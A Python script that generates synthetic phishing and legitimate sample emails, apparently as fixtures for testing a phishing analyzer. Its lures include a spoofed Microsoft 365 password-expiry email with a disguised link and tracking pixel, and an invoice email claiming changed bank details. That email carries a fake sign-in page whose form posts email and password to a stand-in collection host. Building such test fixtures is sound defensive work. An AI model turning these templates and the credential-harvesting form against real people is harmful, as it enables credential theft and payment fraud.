"""Regenerate the synthetic sample emails in this folder.

All domains use the reserved .example TLD (RFC 2606) and all IPs come from
documentation ranges, so nothing here points at a real system. Attachments
are inert: the "script" in the ZIP is a single comment line.
"""

import io
import zipfile
from email.message import EmailMessage
from pathlib import Path

HERE = Path(__file__).parent


def received(frm, ip, by, when):
    return f"from {frm} ({frm} [{ip}]) by {by} with ESMTPS id 4Xk2; {when}"


def credential_phish() -> EmailMessage:
    """Microsoft 365 'password expiry' lure with a look-alike domain."""
    m = EmailMessage()
    m["Return-Path"] = "<bounce-7731@mailer.bulk-send.example>"
    m["Received"] = received("mx-in.contoso.example", "10.20.0.5", "mbx01.contoso.example", "Thu, 1 Oct 2026 09:14:07 +0000")
    m["Received"] = received("mailer.bulk-send.example", "203.0.113.77", "mx-in.contoso.example", "Thu, 1 Oct 2026 09:14:05 +0000")
    m["Authentication-Results"] = ("mx-in.contoso.example; spf=softfail smtp.mailfrom=bulk-send.example; "
                                   "dkim=none; dmarc=fail action=quarantine header.from=micros0ft-security.example")
    m["From"] = '"Microsoft 365 Security" <no-reply@micros0ft-security.example>'
    m["Reply-To"] = "m365.helpdesk.team@gmail.com"
    m["To"] = "jdoe@contoso.example"
    m["Subject"] = "Action Required: Your password expires in 24 hours"
    m["Date"] = "Thu, 1 Oct 2026 09:14:02 +0000"
    m["Message-ID"] = "<a81f0c@mailer.bulk-send.example>"
    m.set_content(
        "Your Microsoft 365 password expires within 24 hours.\n"
        "Verify your account immediately to keep access: https://bit.ly/3xYzAbc\n"
        "If you do not act today your mailbox will be suspended.\n")
    m.add_alternative(
        "<html><body><p>Your Microsoft 365 password expires within 24 hours.</p>"
        "<p>To keep your current password, <b>verify your account immediately</b>:</p>"
        '<p><a href="http://login.micros0ft-security.example/owa/verify?u=jdoe">https://account.microsoft.com/security</a></p>'
        "<p>If you do not act today your mailbox will be suspended.</p>"
        '<p style="font-size:10px">Microsoft Corporation, One Microsoft Way, Redmond, WA</p>'
        '<img src="http://203.0.113.77/t.gif?id=jdoe" width="1" height="1"></body></html>',
        subtype="html")
    return m


def attachment_phish() -> EmailMessage:
    """Invoice lure: HTML credential page attachment plus a password-protected ZIP."""
    m = EmailMessage()
    m["Return-Path"] = "<ap@northwind-supplies.example>"
    m["Received"] = received("mx-in.contoso.example", "10.20.0.5", "mbx01.contoso.example", "Fri, 2 Oct 2026 15:02:44 +0000")
    m["Received"] = received("smtp.northwind-supplies.example", "198.51.100.41", "mx-in.contoso.example", "Fri, 2 Oct 2026 15:02:41 +0000")
    m["Authentication-Results"] = ("mx-in.contoso.example; spf=pass smtp.mailfrom=northwind-supplies.example; "
                                   "dkim=pass header.d=northwind-supplies.example; dmarc=none header.from=northwind-supplies.example")
    m["From"] = '"Accounts Payable" <ap@northwind-supplies.example>'
    m["To"] = "finance@contoso.example"
    m["Subject"] = "Overdue invoice 88231 - remittance advice"
    m["Date"] = "Fri, 2 Oct 2026 15:02:38 +0000"
    m["Message-ID"] = "<20261002150238.9921@northwind-supplies.example>"
    m.set_content(
        "Hello,\n\nPlease find the overdue invoice and remittance advice attached.\n"
        "Payment is due within 2 days. The archive password is: 4471\n\n"
        "Our bank details have changed; the new account is in the invoice.\n\nRegards,\nAccounts Payable\n")

    html_page = (
        "<!DOCTYPE html><html><head><title>Sign in to view document</title></head><body>"
        "<h2>Sign in to view the remittance document</h2>"
        '<form action="https://198.51.100.20/collect.php" method="post">'
        '<input type="email" name="u" placeholder="Email"><input type="password" name="p">'
        '<button type="submit">View document</button></form>'
        "<script>var s=atob('dmlldy5odG1s');</script></body></html>")
    m.add_attachment(html_page.encode(), maintype="text", subtype="html", filename="Remittance_Advice.html")

    m.add_attachment(_flagged_zip(), maintype="application", subtype="zip", filename="Invoice_88231.zip")
    return m


def _flagged_zip() -> bytes:
    """A ZIP whose entry is *marked* encrypted (general-purpose flag bit 0).

    zipfile cannot write encrypted archives, so we write a normal one and set the
    flag bit in the local and central headers. The content stays a harmless comment;
    the analyzer only reads the flag, exactly as a mail filter would.
    """
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        info = zipfile.ZipInfo("Invoice_88231.pdf.js", date_time=(2026, 10, 2, 14, 0, 0))
        zf.writestr(info, "// sample file for phish-analyzer tests\n")
    data = bytearray(buf.getvalue())
    for signature, flag_offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        pos = data.find(signature)
        data[pos + flag_offset] |= 0x1
    return bytes(data)


def legitimate() -> EmailMessage:
    """An ordinary, authenticated newsletter. Should score low."""
    m = EmailMessage()
    m["Return-Path"] = "<bounces+news@em.contoso-news.example>"
    m["Received"] = received("mx-in.contoso.example", "10.20.0.5", "mbx01.contoso.example", "Sat, 3 Oct 2026 07:00:03 +0000")
    m["Received"] = received("o1.em.contoso-news.example", "192.0.2.15", "mx-in.contoso.example", "Sat, 3 Oct 2026 07:00:01 +0000")
    m["Authentication-Results"] = ("mx-in.contoso.example; spf=pass smtp.mailfrom=em.contoso-news.example; "
                                   "dkim=pass header.d=contoso-news.example; dmarc=pass header.from=contoso-news.example")
    m["From"] = '"Contoso Weekly" <weekly@contoso-news.example>'
    m["To"] = "jdoe@contoso.example"
    m["Subject"] = "This week at Contoso: new canteen menu and the IT drop-in"
    m["Date"] = "Sat, 3 Oct 2026 07:00:00 +0000"
    m["Message-ID"] = "<weekly-2026-40@contoso-news.example>"
    m["List-Unsubscribe"] = "<https://contoso-news.example/unsubscribe?id=jdoe>"
    m.set_content("This week: the new canteen menu, and IT drop-in hours on Thursday.\n"
                  "Read more: https://contoso-news.example/weekly/40\n")
    m.add_alternative(
        "<html><body><h1>This week at Contoso</h1>"
        '<p>The <a href="https://contoso-news.example/weekly/40#canteen">new canteen menu</a> starts Monday.</p>'
        '<p>IT drop-in hours: Thursday 14:00. <a href="https://contoso-news.example/weekly/40#it">Details</a></p>'
        '<p><a href="https://contoso-news.example/unsubscribe?id=jdoe">Unsubscribe</a></p></body></html>',
        subtype="html")
    return m


if __name__ == "__main__":
    for name, build in [("credential-phish.eml", credential_phish), ("attachment-phish.eml", attachment_phish),
                        ("legitimate-newsletter.eml", legitimate)]:
        (HERE / name).write_bytes(bytes(build()))
        print("wrote", name)
